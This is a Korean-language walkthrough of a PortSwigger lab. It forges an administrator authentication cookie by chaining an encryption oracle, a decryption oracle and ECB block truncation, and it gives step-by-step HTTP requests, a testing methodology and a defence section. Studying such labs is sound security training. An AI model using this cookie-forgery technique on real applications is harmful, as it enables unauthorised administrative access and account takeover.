# Lab: Authentication bypass via encryption oracle

## 개요

- **난이도**: Practitioner
- **주제**: Business Logic — 암호화/복호화 오라클 / ECB 블록 조작 / 인증 쿠키 위조
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-authentication-bypass-via-encryption-oracle

## 목표

애플리케이션이 노출한 **암호화 오라클**을 이용해 `stay-logged-in` 쿠키를 위조하고,
administrator 로 인증을 우회해 `carlos` 를 삭제한다.

- 계정: `wiener:peter`
- 대상 쿠키: `stay-logged-in`
- 목표: 위조 쿠키로 `/admin` 접근 → `carlos` 삭제

## 배경 개념 — 암호화 오라클과 ECB

```
[stay-logged-in 쿠키]
  로그인 시 "Stay logged in" 을 선택하면 발급되는 쿠키.
  내부적으로 username:timestamp 형식의 평문을 암호화한 값이다.
  예) wiener:1598530205184

[암호화 오라클]
  댓글 작성 시 email 이 유효하지 않으면,
  서버가 다음 문자열을 암호화해 notification 쿠키로 내려준다.
    "Invalid email address: " + 입력한 email
  → 공격자는 원하는 평문을 암호화된 형태로 얻을 수 있다.

[복호화 오라클]
  GET 요청에 notification 쿠키를 담아 보내면,
  서버가 이를 복호화한 결과를 에러 메시지에 그대로 반영한다.
  → 공격자는 임의의 암호문을 복호화해 평문을 얻을 수 있다.

[ECB 모드]
  블록 암호가 ECB 로 동작하면 같은 평문 블록은 항상 같은 암호문 블록이 된다.
  IV 가 없고 각 블록이 독립적으로 복호화되므로,
  앞쪽 블록을 잘라내는 것만으로 원하는 평문 블록부터 시작하는
  새로운 암호문을 만들 수 있다.
```

## 취약 지점

```
[근본 원인]
  1) 암호화/복호화 오라클이 일반 사용자에게 노출되어 있다.
  2) 인증 쿠키가 ECB 모드로 암호화되어 블록 단위 조작이 가능하다.
  3) 암호문에 대한 무결성 검증(MAC/서명)이 없다.
  4) 복호화 결과를 에러 메시지에 그대로 반영한다.
  5) 쿠키의 평문 형식(username:timestamp)을 공격자가 추론/재구성할 수 있다.
  6) "Invalid email address: " 고정 prefix 가 블록 경계에 맞춰질 수 있다.
```

## 공격 단계

### 1단계 — stay-logged-in 쿠키 관찰

"Stay logged in" 옵션으로 로그인하고 댓글을 작성해 요청/응답을 관찰한다.

```http
POST /login HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener&password=peter&stay-logged-in=on
```

```
[응답]
  Set-Cookie: stay-logged-in=<암호화된 값>
  → URL-encoded Base64 형태의 암호문
```

### 2단계 — 암호화/복호화 오라클 확인

유효하지 않은 email 로 댓글을 작성한다.

```http
POST /post/comment HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&postId=1&comment=hello&name=test&email=invalid&website=
```

```
[응답]
  302 → /post?postId=1
  Set-Cookie: notification=<암호화된 값>
```

이어서 notification 쿠키를 담아 게시글을 조회한다.

```http
GET /post?postId=1 HTTP/1.1
Host: <lab-host>
Cookie: notification=<암호화된 값>
```

```
[결과]
  Invalid email address: invalid
  → 복호화 결과가 에러 메시지에 그대로 출력된다.
```

```
[정리]
  POST /post/comment 의 email 파라미터 → 임의 평문 암호화
  notification 쿠키                     → 임의 암호문 복호화
```

### 3단계 — stay-logged-in 쿠키 복호화

`stay-logged-in` 쿠키 값을 notification 쿠키에 넣어 복호화한다.

```http
GET /post?postId=1 HTTP/1.1
Host: <lab-host>
Cookie: notification=<stay-logged-in 값>
```

```
[결과]
  wiener:1598530205184
  → 쿠키 평문 형식은 username:timestamp
```

```
[확보]
  administrator 로 위조할 때 사용할 timestamp
```

### 4단계 — administrator 쿠키 평문 구성 및 암호화

email 파라미터에 다음 값을 넣어 암호화한다.

```
xxxxxxxxxadministrator:<timestamp>
```

```
[이유]
  고정 prefix "Invalid email address: " = 23 bytes
  앞에 9 bytes(xxxxxxxxx)를 추가하면 prefix+추가분 = 32 bytes = 정확히 2 블록
  → 앞 2 블록을 제거하면 administrator:<timestamp> 블록부터 시작하는
    암호문을 만들 수 있다.
```

```http
POST /post/comment HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&postId=1&comment=hello&name=test&email=xxxxxxxxxadministrator:<timestamp>&website=
```

```
[응답]
  Set-Cookie: notification=<새 암호문>
```

복호화 오라클로 확인하면 다음처럼 나온다.

```
Invalid email address: xxxxxxxxxadministrator:<timestamp>
```

### 5단계 — 앞 2 블록 제거로 쿠키 위조

notification 쿠키를 URL-decode → Base64-decode 한 뒤,
**앞 32 bytes(2 블록)를 제거**한다. 다시 Base64/URL-encode 하면
`administrator:<timestamp>` 를 암호화한 것과 동일한 쿠키가 된다.

```
[블록 구조]
  P1: "Invalid email ad"        (16)
  P2: "dress: xxxxxxxxx"        (prefix 나머지 7 + x 9 = 16)
  P3: "administrator:<time..."  ← 여기부터 사용
  ...

  C1, C2 를 제거 → C3 부터 시작
  ECB 이므로 C3 는 P3 를 그대로 복호화한다.
```

```
[검증]
  위조한 값을 notification 쿠키로 복호화해 보면
  "administrator:<timestamp>" 만 출력된다.
```

### 6단계 — 위조 쿠키로 관리자 인증 및 carlos 삭제

세션 쿠키 없이 `stay-logged-in` 만 위조 값으로 설정해 요청한다.

```http
GET /admin HTTP/1.1
Host: <lab-host>
Cookie: stay-logged-in=<위조한 값>
```

```
[결과]
  200 OK
  관리자 패널 표시 → administrator 인증 우회 성공
```

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-host>
Cookie: stay-logged-in=<위조한 값>
```

```
[정리]
  stay-logged-in 쿠키 복호화 → wiener:<timestamp>
    → xxxxxxxxxadministrator:<timestamp> 암호화
    → URL/Base64 디코드 후 앞 32 bytes 제거
    → 재인코딩한 쿠키로 /admin 접근
    → carlos 삭제 → 랩 해결
```

## ECB 블록 조작 검증

```
[확인 방법]
  같은 평문 블록이 반복되도록 email 을 구성해 암호화한 뒤
  암호문 블록을 비교한다.

  예) prefix 23 bytes + 9 bytes = 32 bytes 이후에
      16 bytes 'A' 를 두 번 연속 배치
      → 암호문 C3 == C4 이면 ECB 로 동작함을 확인할 수 있다.

[의미]
  IV 가 없고 블록이 독립적이므로,
  앞쪽 블록을 제거/교환/재배치해 원하는 평문을 만들 수 있다.
```

## 암호화 오라클 테스트 방법론

```
[1] 암호화되는 입력 지점 찾기
  - 쿠키, 토큰, 알림, 에러 메시지, 저장되는 사용자 입력.
  - 입력이 암호화되어 응답/쿠키로 돌아오는지 확인.

[2] 복호화 반사 지점 찾기
  - 암호문을 넣었을 때 평문이 응답에 반사되는지.
  - 에러 메시지, 디버그 출력, 알림 등.

[3] 암호 모드/구조 판별
  - 동일 평문 블록 반복 시 동일 암호문 블록이 나오면 ECB.
  - 블록 크기(16), padding, IV 포함 여부 확인.
  - 고정 prefix 길이를 파악해 블록 경계에 맞춘다.

[4] 블록 조작
  - prefix 제거, 블록 잘라내기/붙이기, 블록 교환.
  - 자르기 후 복호화 오라클로 결과 검증.

[5] 인증 우회
  - 위조한 쿠키/토큰으로 관리자 기능 접근.
  - 서버가 무결성(MAC/서명)을 검증하는지 확인.
```

## 방어

```
[근본 원칙]
  암호화는 "기밀성"만 제공한다. 인증/무결성은 별도의 MAC/서명으로 보장해야 한다.
  암호화/복호화 오라클을 사용자에게 노출하지 않는다.

[구체적 방어]
  1. 인증된 암호화(AEAD) 사용
     - AES-GCM 등으로 기밀성 + 무결성을 함께 보장.
     - 쿠키 변조 시 복호화 단계에서 즉시 거부.
     - ECB/CBC without MAC 사용 금지.

  2. 오라클 노출 제거
     - 사용자 입력을 암호화해 돌려주는 기능을 제거.
     - 복호화 결과를 에러 메시지/응답에 반사하지 않는다.
     - 상세 에러는 서버 로그에만 기록.

  3. 쿠키/토큰 설계
     - 인증 상태는 서버 세션으로 관리.
     - 쿠키에는 서명된 최소 정보만 담고, 역할은 서버에서 조회.
     - username/timestamp 를 암호문에 직접 넣지 않거나,
       서명 검증 후에만 사용.

  4. 고정 prefix/블록 경계 의존 제거
     - 사용자 입력과 고정 문자열을 함께 암호화하는 구조를 피한다.
     - 입력 길이/블록 경계에 따른 오라클 차이를 만들지 않는다.

  5. 테스트
     - 동일 블록 반복, prefix 길이 조정, 블록 절단/교환 테스트.
     - 쿠키 위조 시 인증이 거부되는지 회귀 테스트.
```

## 핵심 정리

- `stay-logged-in` 쿠키는 `username:timestamp` 평문을 **ECB 로 암호화**한 값이었다.
- 잘못된 email 입력으로 **암호화 오라클**, notification 쿠키로 **복호화 오라클**을 사용할 수 있었다.
- 고정 prefix(23 bytes)에 9 bytes를 추가해 32 bytes(2 블록)로 맞춘 뒤,
  암호문 앞 32 bytes를 제거해 `administrator:<timestamp>` 쿠키를 위조했다.
- 세션 없이 위조 쿠키만으로 관리자 인증을 우회하고 `carlos` 를 삭제했다.
- 방어는 **AEAD/서명 기반 무결성 + 오라클 노출 제거 + 서버 측 세션/역할 관리**이다.

## 배운 점

- 암호화는 인증이 아니다. 무결성 검증(MAC/서명)이 없으면 블록 조작에 취약하다.
- 암호화/복호화 오라클이 있으면 공격자는 원하는 평문을 암호화하거나 암호문을 해독할 수 있다.
- ECB 는 동일 블록 패턴을 노출하고, 블록 절단/재배치로 평문을 조작할 수 있다.
- 인증 쿠키에 사용자 입력과 고정 prefix를 함께 암호화하는 설계는 블록 경계 공격의 좋은 표적이 된다.
